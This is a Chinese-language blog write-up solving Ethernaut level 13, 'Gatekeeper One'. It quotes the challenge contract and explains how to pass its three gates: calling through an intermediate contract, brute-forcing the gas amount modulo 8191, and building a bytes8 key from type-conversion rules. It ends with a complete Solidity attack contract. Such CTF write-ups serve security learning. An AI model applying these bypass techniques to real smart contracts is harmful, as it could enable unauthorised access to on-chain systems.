---
title: "Ethernaut 13 · Gatekeeper One"
status: "published"
publishedAt: "2023-01-23T12:00:00+08:00"
summary: "梳理不同数据类型之间的转换规则。"
category: "Ethernaut"
seriesOrder: 13
tags: ["Ethernaut", "合约安全", "类型转换", "权限管理"]
---

![文章封面](./images/photo-5b7883cb1243.webp)

这个题的目标是让我们成功注册

```solidity
*// SPDX-License-Identifier: MIT*pragma solidity ^0.8.0;

contract GatekeeperOne {

  address public entrant;

  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }

  modifier gateTwo() {
    require(gasleft() % 8191 == 0);
    _;
  }

  modifier gateThree(bytes8 _gateKey) {
      require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
      require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
      require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
    _;
  }

  function enter(bytes8 _gateKey) public gateOne gateTwo gateThree(_gateKey) returns (bool) {
    entrant = tx.origin;
    return true;
  }
}
```

可以看到这里有三个函数修饰器，要想成功注册，我们就需要完成这个三个函数修饰器，我们一个一个来看

第一个
  modifier gateOne() {
    require(msg.sender != tx.origin);
    _;
  }我们要弄清楚msg.sender 和 tx.origin的区别，一个是合约的消息调用者，可以是外部账户，也可以是合约账户，第二个一定是外部账户，外部账户通过一个合约A取调用合约B，那么B的msg.sender是A，B的tx.origin是外部账户，所以要完成第一个修饰器，只需要创建一个合约来攻击就好

第二个modifier gateTwo() {
    require(gasleft() % 8191 == 0);
    _;
  }是有关于gas的修饰器，方法一是我们可以通过debug看看这个函数花费了多少gas，然后再把这个gas加上一个数变成8191的倍数，方法二就是暴力破解，直接将gas循环8191次，一定能找到一个符合规定的gas（但是这个gas应该设置大一点）

```solidity
for(uint256 i = 0; i< 8191;i++){
            (bool result,) = address(gateOne).call{gas: i + 8191 * 10}(abi.encodeWithSignature("enter(bytes8)",key));
            if(result){
                break;
            }
```

第三个 modifier gateThree(bytes8 _gateKey) {
      require(uint32(uint64(_gateKey)) == uint16(uint64(_gateKey)), "GatekeeperOne: invalid gateThree part one");
      require(uint32(uint64(_gateKey)) != uint64(_gateKey), "GatekeeperOne: invalid gateThree part two");
      require(uint32(uint64(_gateKey)) == uint16(uint160(tx.origin)), "GatekeeperOne: invalid gateThree part three");
    _;
  }我们需要知道solidity中bytes的补位规则，由长变短，取低位，由短变长，高位补0，长短比较，短的高位补0，所以细看这个需求，不难看出，我们需要的_gatekey的格式应该是111111110000XXXX(后四位是你的钱包地址后四位。

所以，我们的完整攻击合约是：

```
contract Hack {
    GatekeeperOne gateOne = GatekeeperOne(0xa3274C2D04139CB72F85b69Ea3EbFABC49c4fC38)//你的题目地址;
    bytes8 key = 0x1111111100005474;
    function attack1() public {
        for(uint256 i = 0; i< 8191;i++){
            (bool result,) = address(gateOne).call{gas: i + 8191 * 10}(abi.encodeWithSignature("enter(bytes8)",key));
            if(result){
                break;
            }
        }
   }}
```

![Ethernaut 13 · Gatekeeper One · 图 1](./images/figure-01.png)
